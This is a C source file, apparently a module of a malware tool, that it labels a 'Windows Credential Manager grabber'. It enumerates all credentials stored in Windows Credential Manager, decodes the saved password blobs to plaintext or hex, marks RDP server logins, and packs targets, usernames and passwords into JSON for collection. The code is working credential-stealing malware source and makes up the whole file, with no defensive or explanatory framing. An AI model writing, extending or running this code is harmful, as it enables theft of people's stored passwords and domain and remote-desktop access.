#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <wincred.h>

/* ── Windows Credential Manager grabber ────────────────────────────────
   Uses CredEnumerateW to iterate all stored generic/domain credentials.
   Filters TERMSRV/* targets for RDP saved credentials. */

/* Convert wide string to UTF-8 — caller frees result */
static char *wide_to_utf8(const wchar_t *ws) {
    if (!ws) return _strdup("");
    int len = WideCharToMultiByte(CP_UTF8, 0, ws, -1, NULL, 0, NULL, NULL);
    if (len <= 0) return _strdup("");
    char *out = (char *)malloc(len);
    if (!out) return _strdup("");
    WideCharToMultiByte(CP_UTF8, 0, ws, -1, out, len, NULL, NULL);
    return out;
}

void creds_grab_windows(json_buf_t *j, json_buf_t *errors) {
    jb_begin_arr(j, "windows_credentials");

    DWORD count = 0;
    PCREDENTIALW *creds = NULL;

    if (!CredEnumerateW(NULL, 0, &count, &creds)) {
        DWORD err = GetLastError();
        if (err == ERROR_NOT_FOUND) {
            /* No credentials stored — not an error */
        } else {
            char msg[128];
            snprintf(msg, sizeof(msg), "CredEnumerateW failed: %lu", (unsigned long)err);
            jb_add_error(errors, "windows_credentials", msg);
        }
        jb_end_arr(j);
        return;
    }

    for (DWORD i = 0; i < count; i++) {
        PCREDENTIALW cred = creds[i];

        char *target = wide_to_utf8(cred->TargetName);
        char *user = wide_to_utf8(cred->UserName);

        /* Extract password from CredentialBlob (may be binary or UTF-16) */
        char password[512] = "";
        if (cred->CredentialBlob && cred->CredentialBlobSize > 0) {
            /* Try interpreting as UTF-16LE string */
            int pwlen = WideCharToMultiByte(CP_UTF8, 0,
                (LPCWCH)cred->CredentialBlob,
                cred->CredentialBlobSize / sizeof(WCHAR),
                password, sizeof(password) - 1, NULL, NULL);
            if (pwlen > 0) {
                password[pwlen] = '\0';
            } else {
                /* Fall back to raw bytes as hex */
                size_t maxhex = (sizeof(password) - 1) / 2;
                size_t bloblen = cred->CredentialBlobSize;
                if (bloblen > maxhex) bloblen = maxhex;
                for (size_t b = 0; b < bloblen; b++)
                    snprintf(password + b * 2, 3, "%02x", cred->CredentialBlob[b]);
            }
        }

        /* Determine type string */
        const char *type_str = "generic";
        if (cred->Type == CRED_TYPE_DOMAIN_PASSWORD)
            type_str = "domain";
        else if (cred->Type == CRED_TYPE_DOMAIN_CERTIFICATE)
            type_str = "certificate";

        /* Check if this is an RDP credential */
        int is_rdp = 0;
        if (target && (strstr(target, "TERMSRV/") || strstr(target, "termsrv/")))
            is_rdp = 1;

        jb_begin_obj(j);
        jb_kv(j, "target", target);
        jb_kv(j, "username", user);
        jb_kv(j, "password", password);
        jb_kv(j, "type", type_str);
        jb_kv_bool(j, "is_rdp", is_rdp);
        jb_end_obj(j);

        free(target);
        free(user);
    }

    CredFree(creds);
    jb_end_arr(j);
}
